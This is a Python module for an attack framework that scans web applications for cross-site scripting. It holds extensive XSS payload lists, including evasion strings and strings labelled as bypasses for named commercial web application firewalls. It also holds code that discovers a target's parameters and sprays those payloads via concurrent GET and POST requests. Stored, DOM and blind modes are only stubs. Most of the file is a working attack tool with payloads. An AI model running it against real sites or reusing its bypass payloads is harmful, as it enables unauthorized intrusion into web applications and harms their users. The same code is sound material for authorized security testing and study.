#!/usr/bin/env python3
"""
Advanced Cross-Site Scripting (XSS) Attack Module
Comprehensive XSS testing with multiple vectors and evasion techniques
"""

import asyncio
import time
import random
import string
import urllib.parse
import base64
import html
import json
import re
from typing import Dict, List, Any, Optional, Set, Tuple
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

# Try to import aiohttp, fall back to requests if not available
try:
    import aiohttp
    AIOHTTP_AVAILABLE = True
except ImportError:
    AIOHTTP_AVAILABLE = False
    print("Warning: aiohttp not available, using requests for HTTP operations")

import requests
from requests.sessions import Session
from .base_attack import BaseAttack

class XSSAttack(BaseAttack):
    """Advanced Cross-Site Scripting attack with multiple vectors and evasion techniques"""
    
    def __init__(self):
        super().__init__()
        self.category = "Web Application"
        
        # Attack statistics
        self.payloads_tested = 0
        self.successful_injections = []
        self.vulnerable_parameters = set()
        self.reflected_payloads = []
        self.stored_payloads = []
        self.dom_based_findings = []
        
        # Session management
        self.session = None
        self.cookies = {}
        self.headers = {}
        
        # XSS Payload Collections
        self.basic_payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            '<iframe src="javascript:alert(\'XSS\')">',
            '<body onload=alert("XSS")>',
            '<input type="image" src=x onerror=alert("XSS")>',
            '<object data="javascript:alert(\'XSS\')">',
            '<embed src="javascript:alert(\'XSS\')">',
            '<applet code="javascript:alert(\'XSS\')">',
            '<meta http-equiv="refresh" content="0;javascript:alert(\'XSS\')">'
        ]
        
        self.advanced_payloads = [
            # Event handlers
            '<div onmouseover=alert("XSS")>',
            '<a href="javascript:alert(\'XSS\')">Click</a>',
            '<button onclick=alert("XSS")>',
            '<form><input type=submit formaction=javascript:alert("XSS")>',
            '<marquee onstart=alert("XSS")>',
            '<video><source onerror=alert("XSS")>',
            '<audio src=x onerror=alert("XSS")>',
            '<details open ontoggle=alert("XSS")>',
            '<summary onclick=alert("XSS")>',
            
            # Template injections
            '{{constructor.constructor("alert(\'XSS\')")()}}',
            '${alert("XSS")}',
            '#{alert("XSS")}',
            '<%= alert("XSS") %>',
            
            # Data URIs
            '<iframe src="data:text/html,<script>alert(\'XSS\')</script>">',
            '<object data="data:text/html,<script>alert(\'XSS\')</script>">',
            
            # CSS injections
            '<style>@import"javascript:alert(\'XSS\')";</style>',
            '<link rel=stylesheet href="javascript:alert(\'XSS\')">',
            '<style>body{background:url("javascript:alert(\'XSS\')")}</style>',
            
            # Protocol handlers
            '<a href="data:text/html,<script>alert(\'XSS\')</script>">',
            '<a href="vbscript:alert(\'XSS\')">',
            '<a href="livescript:alert(\'XSS\')">'
        ]
        
        self.evasion_payloads = [
            # Case variations
            '<ScRiPt>alert("XSS")</ScRiPt>',
            '<SCRIPT>alert("XSS")</SCRIPT>',
            
            # Encoding variations
            '<script>alert(String.fromCharCode(88,83,83))</script>',
            '<img src=x onerror=\x61lert("XSS")>',
            '<img src=x onerror=&#97;lert("XSS")>',
            '<img src=x onerror=&#x61;lert("XSS")>',
            
            # Bypass filters
            '<script>eval(String.fromCharCode(97,108,101,114,116,40,34,88,83,83,34,41))</script>',
            '<img src="javascript&#58;alert(\'XSS\')">',
            '<img src="java\0script:alert(\'XSS\')">',
            '<img src="java\tscript:alert(\'XSS\')">',
            '<img src="java\rscript:alert(\'XSS\')">',
            '<img src="java\nscript:alert(\'XSS\')">',
            
            # Comment evasion
            '<img src=x o/**/nerror=alert("XSS")>',
            '<img src=x onerror=al/**/ert("XSS")>',
            '<!--<img src=x onerror=alert("XSS")>-->',
            
            # Concatenation
            '<script>alert("X"+"SS")</script>',
            '<script>alert(/XSS/.source)</script>',
            '<script>alert(window["alert"]("XSS"))</script>',
            
            # Unicode evasion
            '<img src=x onerror=\u0061lert("XSS")>',
            '<img src=x onerror=\u0061\u006cert("XSS")>',
            
            # Double encoding
            '%253Cscript%253Ealert("XSS")%253C/script%253E',
            '%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%22%58%53%53%22%29%3C%2F%73%63%72%69%70%74%3E'
        ]
        
        self.context_payloads = {
            'html': [
                '<script>alert("XSS")</script>',
                '<img src=x onerror=alert("XSS")>',
                '<svg onload=alert("XSS")>'
            ],
            'attribute': [
                '" onmouseover=alert("XSS") "',
                "' onmouseover=alert('XSS') '",
                'javascript:alert("XSS")',
                '" autofocus onfocus=alert("XSS") "'
            ],
            'script': [
                'alert("XSS")',
                '";alert("XSS");//',
                "';alert('XSS');//",
                'var a=1;alert("XSS");var b=2'
            ],
            'url': [
                'javascript:alert("XSS")',
                'data:text/html,<script>alert("XSS")</script>',
                'vbscript:alert("XSS")'
            ],
            'css': [
                'expression(alert("XSS"))',
                'url("javascript:alert(\'XSS\')")',
                '@import"javascript:alert(\'XSS\')"'
            ]
        }
        
        # WAF bypass techniques - FIXED: Properly closed the list
        self.waf_bypass_payloads = [
            # Cloudflare bypass
            '<svg/onload=alert`XSS`>',
            '<img src=1 onerror=alert`XSS`>',
            '<iframe srcdoc="<script>alert`XSS`</script>">',
            
            # ModSecurity bypass
            '<script>alert(String.fromCharCode(88,83,83))</script>',
            '<img src=x:prompt(1) onerror=eval(src) alt=XSS>',
            '<svg><script>alert&lpar;\'XSS\'&rpar;</script>',
            
            # AWS WAF bypass
            '<script>alert(/XSS/.source)</script>',
            '<img src=x onerror=prompt`XSS`>',
            '<svg onload=confirm(/XSS/)>',
            
            # Imperva bypass
            '<script>alert(window["al"+"ert"]("XSS"))</script>',
            '<img src=x onerror=eval(atob("YWxlcnQoIlhTUyIp"))>',
            
            # F5 ASM bypass
            '<iframe src=javascript:alert(/XSS/)>',
            '<object data=javascript:alert(/XSS/)>',
            '<embed src=javascript:alert(/XSS/)>'
        ]
        
        # DOM XSS vectors
        self.dom_xss_vectors = [
            'location.hash',
            'location.search',
            'document.referrer',
            'window.name',
            'document.cookie',
            'localStorage',
            'sessionStorage',
            'document.getElementById().innerHTML',
            'document.write',
            'eval',
            'setTimeout',
            'setInterval'
        ]
    
    def get_name(self) -> str:
        """Return the name of the attack"""
        return "Advanced XSS Attack"
    
    def get_description(self) -> str:
        """Return the description of the attack"""
        return "Comprehensive Cross-Site Scripting testing with multiple vectors, evasion techniques, and WAF bypass methods"
    
    def get_parameters(self) -> Dict[str, Any]:
        """Define attack parameters"""
        return [
            {
                "name": "attack_mode",
                "type": "select",
                "description": "Type of XSS attack to perform",
                "options": ["reflected", "stored", "dom_based", "comprehensive", "blind"],
                "default": "comprehensive"
            },
            {
                "name": "payload_intensity",
                "type": "select", 
                "description": "Intensity level of payload testing",
                "options": ["basic", "advanced", "evasion", "waf_bypass", "all"],
                "default": "all"
            },
            {
                "name": "target_parameters",
                "type": "text",
                "description": "Specific parameters to test (comma-separated) or 'auto' for automatic discovery",
                "default": "auto"
            },
            {
                "name": "injection_points",
                "type": "text",
                "description": "Injection points to test (GET, POST, COOKIE, HEADER)",
                "default": "GET,POST,COOKIE,HEADER"
            },
            {
                "name": "context_detection",
                "type": "boolean",
                "description": "Enable automatic context detection for targeted payloads",
                "default": True
            },
            {
                "name": "blind_xss_callback",
                "type": "text",
                "description": "Callback URL for blind XSS detection (optional)",
                "default": ""
            },
            {
                "name": "custom_payloads",
                "type": "text",
                "description": "Custom payloads (one per line, base64 encoded for complex payloads)",
                "default": ""
            },
            {
                "name": "concurrent_requests",
                "type": "int",
                "description": "Number of concurrent requests",
                "min": 1,
                "max": 50,
                "default": 10
            },
            {
                "name": "delay_between_requests",
                "type": "float",
                "description": "Delay between requests (seconds)",
                "min": 0.1,
                "max": 5.0,
                "default": 0.5
            },
            {
                "name": "deep_crawl",
                "type": "boolean",
                "description": "Perform deep crawling to discover more injection points",
                "default": True
            },
            {
                "name": "polyglot_testing",
                "type": "boolean",
                "description": "Test polyglot payloads that work in multiple contexts",
                "default": True
            },
            {
                "name": "response_analysis",
                "type": "boolean", 
                "description": "Perform deep response analysis for potential vulnerabilities",
                "default": True
            }
        ]
    
    def _execute_attack(self) -> None:
        """Execute the XSS attack - Main entry point"""
        try:
            if AIOHTTP_AVAILABLE:
                # Use async version if aiohttp is available
                asyncio.run(self._execute_attack_async())
            else:
                # Fall back to synchronous version
                self._execute_attack_sync()
        except Exception as e:
            self.log(f"XSS Attack failed: {str(e)}")
            raise
    
    async def _execute_attack_async(self) -> None:
        """Execute the XSS attack using aiohttp (async)"""
        try:
            target = self.target
            params = self.params
            
            self.log("Starting Advanced XSS Attack (Async Mode)...")
            
            # Initialize session
            self.session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=30),
                connector=aiohttp.TCPConnector(limit=100)
            )
            
            # Build target URL
            if target.get('use_ssl', False):
                base_url = f"https://{target['host']}:{target.get('port', 443)}"
            else:
                base_url = f"http://{target['host']}:{target.get('port', 80)}"
            
            target_url = urljoin(base_url, target.get('path', '/'))
            
            # Get attack configuration
            attack_mode = params.get('attack_mode', 'comprehensive')
            payload_intensity = params.get('payload_intensity', 'all')
            injection_points = params.get('injection_points', 'GET,POST,COOKIE,HEADER').split(',')
            
            # Discover injection points if auto mode
            if params.get('target_parameters', 'auto') == 'auto':
                injection_parameters = await self._discover_parameters_async(target_url)
            else:
                injection_parameters = params.get('target_parameters', '').split(',')
            
            # Select payloads based on intensity
            payloads = self._get_payloads(payload_intensity)
            
            self.log(f"Testing {len(payloads)} payloads across {len(injection_parameters)} parameters")
            
            # Execute attack based on mode
            if attack_mode == 'reflected':
                await self._test_reflected_xss_async(target_url, injection_parameters, payloads, injection_points)
            elif attack_mode == 'stored':
                await self._test_stored_xss_async(target_url, injection_parameters, payloads, injection_points)
            elif attack_mode == 'dom_based':
                await self._test_dom_xss_async(target_url, injection_parameters, payloads)
            elif attack_mode == 'blind':
                await self._test_blind_xss_async(target_url, injection_parameters, payloads, injection_points)
            else:  # comprehensive
                await self._test_comprehensive_xss_async(target_url, injection_parameters, payloads, injection_points)
            
            # Perform polyglot testing if enabled
            if params.get('polyglot_testing', True):
                await self._test_polyglot_payloads_async(target_url, injection_parameters, injection_points)
            
            self.log(f"XSS Attack completed. Found {len(self.successful_injections)} potential vulnerabilities")
            
        except Exception as e:
            self.log(f"XSS Attack failed: {str(e)}")
            raise
        finally:
            if self.session:
                await self.session.close()
    
    def _execute_attack_sync(self) -> None:
        """Execute the XSS attack using requests (synchronous)"""
        try:
            target = self.target
            params = self.params
            
            self.log("Starting Advanced XSS Attack (Sync Mode)...")
            
            # Initialize session
            self.session = requests.Session()
            
            # Build target URL
            if target.get('use_ssl', False):
                base_url = f"https://{target['host']}:{target.get('port', 443)}"
            else:
                base_url = f"http://{target['host']}:{target.get('port', 80)}"
            
            target_url = urljoin(base_url, target.get('path', '/'))
            
            # Get attack configuration
            attack_mode = params.get('attack_mode', 'comprehensive')
            payload_intensity = params.get('payload_intensity', 'all')
            injection_points = params.get('injection_points', 'GET,POST,COOKIE,HEADER').split(',')
            
            # Discover injection points if auto mode
            if params.get('target_parameters', 'auto') == 'auto':
                injection_parameters = self._discover_parameters_sync(target_url)
            else:
                injection_parameters = params.get('target_parameters', '').split(',')
            
            # Select payloads based on intensity
            payloads = self._get_payloads(payload_intensity)
            
            self.log(f"Testing {len(payloads)} payloads across {len(injection_parameters)} parameters")
            
            # Execute attack based on mode - using sync versions
            if attack_mode == 'reflected':
                self._test_reflected_xss_sync(target_url, injection_parameters, payloads, injection_points)
            elif attack_mode == 'comprehensive':
                self._test_reflected_xss_sync(target_url, injection_parameters, payloads, injection_points)
            
            self.log(f"XSS Attack completed. Found {len(self.successful_injections)} potential vulnerabilities")
            
        except Exception as e:
            self.log(f"XSS Attack failed: {str(e)}")
            raise
        finally:
            if self.session:
                self.session.close()
    
    def _get_payloads(self, intensity: str) -> List[str]:
        """Get payloads based on intensity level"""
        payloads = []
        
        if intensity in ['basic', 'all']:
            payloads.extend(self.basic_payloads)
        
        if intensity in ['advanced', 'all']:
            payloads.extend(self.advanced_payloads)
        
        if intensity in ['evasion', 'all']:
            payloads.extend(self.evasion_payloads)
        
        if intensity in ['waf_bypass', 'all']:
            payloads.extend(self.waf_bypass_payloads)
        
        # Add custom payloads if provided
        custom_payloads = self.params.get('custom_payloads', '')
        if custom_payloads:
            for payload in custom_payloads.split('\n'):
                if payload.strip():
                    try:
                        # Try to decode if base64 encoded
                        decoded = base64.b64decode(payload.strip()).decode('utf-8')
                        payloads.append(decoded)
                    except:
                        payloads.append(payload.strip())
        
        return list(set(payloads))  # Remove duplicates
    
    async def _discover_parameters_async(self, url: str) -> List[str]:
        """Automatically discover parameters from the target (async)"""
        parameters = set()
        
        try:
            # Parse existing URL parameters
            parsed = urlparse(url)
            if parsed.query:
                query_params = parse_qs(parsed.query)
                parameters.update(query_params.keys())
            
            # Fetch the page and analyze forms
            async with self.session.get(url) as response:
                content = await response.text()
                
                # Extract form parameters
                form_inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', content, re.IGNORECASE)
                parameters.update(form_inputs)
                
                # Extract common parameter names from JavaScript
                js_params = re.findall(r'(?:name|id|parameter)["\']?\s*[:=]\s*["\']([a-zA-Z_][a-zA-Z0-9_]*)["\']', content, re.IGNORECASE)
                parameters.update(js_params)
            
            # Add common parameter names
            common_params = [
                'q', 'search', 'query', 'keyword', 'term', 'name', 'email', 'message',
                'comment', 'content', 'text', 'data', 'input', 'value', 'id', 'user',
                'username', 'password', 'title', 'description', 'url', 'link', 'redirect',
                'callback', 'jsonp', 'format', 'type', 'method', 'action'
            ]
            parameters.update(common_params)
            
        except Exception as e:
            self.log(f"Parameter discovery error: {str(e)}")
            # Fall back to common parameters
            parameters = {'q', 'search', 'name', 'email', 'message', 'comment', 'input'}
        
        return list(parameters)
    
    def _discover_parameters_sync(self, url: str) -> List[str]:
        """Automatically discover parameters from the target (sync)"""
        parameters = set()
        
        try:
            # Parse existing URL parameters
            parsed = urlparse(url)
            if parsed.query:
                query_params = parse_qs(parsed.query)
                parameters.update(query_params.keys())
            
            # Fetch the page and analyze forms
            response = self.session.get(url, timeout=10)
            content = response.text
            
            # Extract form parameters
            form_inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', content, re.IGNORECASE)
            parameters.update(form_inputs)
            
            # Add common parameter names
            common_params = [
                'q', 'search', 'query', 'keyword', 'term', 'name', 'email', 'message',
                'comment', 'content', 'text', 'data', 'input', 'value', 'id', 'user'
            ]
            parameters.update(common_params)
            
        except Exception as e:
            self.log(f"Parameter discovery error: {str(e)}")
            # Fall back to common parameters
            parameters = {'q', 'search', 'name', 'email', 'message', 'comment', 'input'}
        
        return list(parameters)
    
    async def _test_reflected_xss_async(self, url: str, parameters: List[str], payloads: List[str], injection_points: List[str]) -> None:
        """Test for reflected XSS vulnerabilities (async)"""
        self.log("Testing Reflected XSS...")
        
        # Create semaphore for concurrent requests
        semaphore = asyncio.Semaphore(self.params.get('concurrent_requests', 10))
        
        tasks = []
        for param in parameters:
            for payload in payloads:
                if not self.is_running:
                    break
                
                if 'GET' in injection_points:
                    task = asyncio.create_task(
                        self._test_reflected_get_async(semaphore, url, param, payload)
                    )
                    tasks.append(task)
                
                if 'POST' in injection_points:
                    task = asyncio.create_task(
                        self._test_reflected_post_async(semaphore, url, param, payload)
                    )
                    tasks.append(task)
        
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)
    
    def _test_reflected_xss_sync(self, url: str, parameters: List[str], payloads: List[str], injection_points: List[str]) -> None:
        """Test for reflected XSS vulnerabilities (sync)"""
        self.log("Testing Reflected XSS...")
        
        for param in parameters:
            if not self.is_running:
                break
                
            for payload in payloads:
                if not self.is_running:
                    break
                
                if 'GET' in injection_points:
                    self._test_reflected_get_sync(url, param, payload)
                
                if 'POST' in injection_points:
                    self._test_reflected_post_sync(url, param, payload)
                
                # Add delay between requests
                time.sleep(self.params.get('delay_between_requests', 0.5))
    
    async def _test_reflected_get_async(self, semaphore: asyncio.Semaphore, url: str, param: str, payload: str) -> None:
        """Test reflected XSS via GET parameter (async)"""
        async with semaphore:
            try:
                if not self.is_running:
                    return
                
                # Create test URL with payload
                parsed_url = urlparse(url)
                query_params = parse_qs(parsed_url.query) if parsed_url.query else {}
                query_params[param] = [payload]
                
                new_query = urlencode(query_params, doseq=True)
                test_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}?{new_query}"
                
                # Send request
                async with self.session.get(test_url) as response:
                    content = await response.text()
                    
                    # Check if payload is reflected
                    if self._is_payload_reflected(payload, content):
                        vulnerability = {
                            'type': 'Reflected XSS',
                            'method': 'GET',
                            'parameter': param,
                            'payload': payload,
                            'url': test_url,
                            'context': self._detect_context(payload, content),
                            'severity': self._assess_severity(payload, content),
                            'timestamp': time.time()
                        }
                        
                        self.successful_injections.append(vulnerability)
                        self.vulnerable_parameters.add(param)
                        self.log(f"Reflected XSS found: {param} -> {payload[:50]}...")
                
                self.payloads_tested += 1
                await asyncio.sleep(self.params.get('delay_between_requests', 0.5))
                
            except Exception as e:
                self.log(f"Error testing reflected GET XSS: {str(e)}")
    
    def _test_reflected_get_sync(self, url: str, param: str, payload: str) -> None:
        """Test reflected XSS via GET parameter (sync)"""
        try:
            if not self.is_running:
                return
            
            # Create test URL with payload
            parsed_url = urlparse(url)
            query_params = parse_qs(parsed_url.query) if parsed_url.query else {}
            query_params[param] = [payload]
            
            new_query = urlencode(query_params, doseq=True)
            test_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}?{new_query}"
            
            # Send request
            response = self.session.get(test_url, timeout=10)
            content = response.text
            
            # Check if payload is reflected
            if self._is_payload_reflected(payload, content):
                vulnerability = {
                    'type': 'Reflected XSS',
                    'method': 'GET',
                    'parameter': param,
                    'payload': payload,
                    'url': test_url,
                    'context': self._detect_context(payload, content),
                    'severity': self._assess_severity(payload, content),
                    'timestamp': time.time()
                }
                
                self.successful_injections.append(vulnerability)
                self.vulnerable_parameters.add(param)
                self.log(f"Reflected XSS found: {param} -> {payload[:50]}...")
            
            self.payloads_tested += 1
            
        except Exception as e:
            self.log(f"Error testing reflected GET XSS: {str(e)}")
    
    async def _test_reflected_post_async(self, semaphore: asyncio.Semaphore, url: str, param: str, payload: str) -> None:
        """Test reflected XSS via POST parameter (async)"""
        async with semaphore:
            try:
                if not self.is_running:
                    return
                
                # Create POST data
                post_data = {param: payload}
                
                # Send request
                async with self.session.post(url, data=post_data) as response:
                    content = await response.text()
                    
                    # Check if payload is reflected
                    if self._is_payload_reflected(payload, content):
                        vulnerability = {
                            'type': 'Reflected XSS',
                            'method': 'POST',
                            'parameter': param,
                            'payload': payload,
                            'url': url,
                            'context': self._detect_context(payload, content),
                            'severity': self._assess_severity(payload, content),
                            'timestamp': time.time()
                        }
                        
                        self.successful_injections.append(vulnerability)
                        self.vulnerable_parameters.add(param)
                        self.log(f"Reflected XSS found: {param} -> {payload[:50]}...")
                
                self.payloads_tested += 1
                await asyncio.sleep(self.params.get('delay_between_requests', 0.5))
                
            except Exception as e:
                self.log(f"Error testing reflected POST XSS: {str(e)}")
    
    def _test_reflected_post_sync(self, url: str, param: str, payload: str) -> None:
        """Test reflected XSS via POST parameter (sync)"""
        try:
            if not self.is_running:
                return
            
            # Create POST data
            post_data = {param: payload}
            
            # Send request
            response = self.session.post(url, data=post_data, timeout=10)
            content = response.text
            
            # Check if payload is reflected
            if self._is_payload_reflected(payload, content):
                vulnerability = {
                    'type': 'Reflected XSS',
                    'method': 'POST',
                    'parameter': param,
                    'payload': payload,
                    'url': url,
                    'context': self._detect_context(payload, content),
                    'severity': self._assess_severity(payload, content),
                    'timestamp': time.time()
                }
                
                self.successful_injections.append(vulnerability)
                self.vulnerable_parameters.add(param)
                self.log(f"Reflected XSS found: {param} -> {payload[:50]}...")
            
            self.payloads_tested += 1
            
        except Exception as e:
            self.log(f"Error testing reflected POST XSS: {str(e)}")
    
    # Placeholder methods for other attack types (to be implemented)
    async def _test_stored_xss_async(self, url: str, parameters: List[str], payloads: List[str], injection_points: List[str]) -> None:
        """Test for stored XSS vulnerabilities (async)"""
        self.log("Stored XSS testing not fully implemented in this version")
    
    async def _test_dom_xss_async(self, url: str, parameters: List[str], payloads: List[str]) -> None:
        """Test for DOM-based XSS vulnerabilities (async)"""
        self.log("DOM XSS testing not fully implemented in this version")
    
    async def _test_blind_xss_async(self, url: str, parameters: List[str], payloads: List[str], injection_points: List[str]) -> None:
        """Test for blind XSS vulnerabilities (async)"""
        self.log("Blind XSS testing not fully implemented in this version")
    
    async def _test_comprehensive_xss_async(self, url: str, parameters: List[str], payloads: List[str], injection_points: List[str]) -> None:
        """Run comprehensive XSS testing (async)"""
        await self._test_reflected_xss_async(url, parameters, payloads, injection_points)
    
    async def _test_polyglot_payloads_async(self, url: str, parameters: List[str], injection_points: List[str]) -> None:
        """Test polyglot payloads (async)"""
        self.log("Polyglot testing not fully implemented in this version")
    
    def _is_payload_reflected(self, payload: str, content: str) -> bool:
        """Check if payload is reflected in the response"""
        # Simple reflection check
        if payload in content:
            return True
        
        # Check for HTML encoded versions
        encoded_payload = html.escape(payload)
        if encoded_payload in content:
            return True
        
        # Check for URL encoded versions
        url_encoded = urllib.parse.quote(payload)
        if url_encoded in content:
            return True
        
        # Check for partial reflection (useful for filter detection)
        payload_parts = re.findall(r'[a-zA-Z]+', payload)
        for part in payload_parts:
            if len(part) > 3 and part.lower() in content.lower():
                # Additional checks to reduce false positives
                if any(keyword in payload.lower() for keyword in ['script', 'alert', 'onerror', 'onload']):
                    return True
        
        return False
    
    def _detect_context(self, payload: str, content: str) -> str:
        """Detect the context where the payload was reflected"""
        payload_pos = content.find(payload)
        if payload_pos == -1:
            return 'unknown'
        
        # Get surrounding context
        start = max(0, payload_pos - 100)
        end = min(len(content), payload_pos + len(payload) + 100)
        context = content[start:end]
        
        # Analyze context
        if re.search(r'<script[^>]*>.*?' + re.escape(payload), context, re.IGNORECASE):
            return 'script'
        elif re.search(r'<[^>]*\s+[^=]*=\s*["\']?[^"\']*?' + re.escape(payload), context, re.IGNORECASE):
            return 'attribute'
        elif re.search(r'<style[^>]*>.*?' + re.escape(payload), context, re.IGNORECASE):
            return 'css'
        elif re.search(r'<!--.*?' + re.escape(payload), context, re.IGNORECASE):
            return 'comment'
        else:
            return 'html'
    
    def _assess_severity(self, payload: str, content: str) -> str:
        """Assess the severity of the XSS vulnerability"""
        context = self._detect_context(payload, content)
        
        # High severity contexts
        if context in ['script', 'html']:
            return 'High'
        
        # Medium severity contexts
        elif context in ['attribute', 'css']:
            return 'Medium'
        
        # Low severity contexts
        else:
            return 'Low'
    
    def log(self, message: str) -> None:
        """Log a message"""
        print(f"[XSS] {message}")
    
    def stop(self) -> None:
        """Stop the attack"""
        self.is_running = False
        self.log("XSS attack stopped")
    
    def get_results(self) -> Dict[str, Any]:
        """Get attack results"""
        return {
            'successful_injections': self.successful_injections,
            'vulnerable_parameters': list(self.vulnerable_parameters),
            'reflected_payloads': self.reflected_payloads,
            'stored_payloads': self.stored_payloads,
            'dom_based_findings': self.dom_based_findings,
            'payloads_tested': self.payloads_tested,
            'attack_duration': time.time() - self.stats.get('start_time', 0) if self.stats.get('start_time') else 0
        }
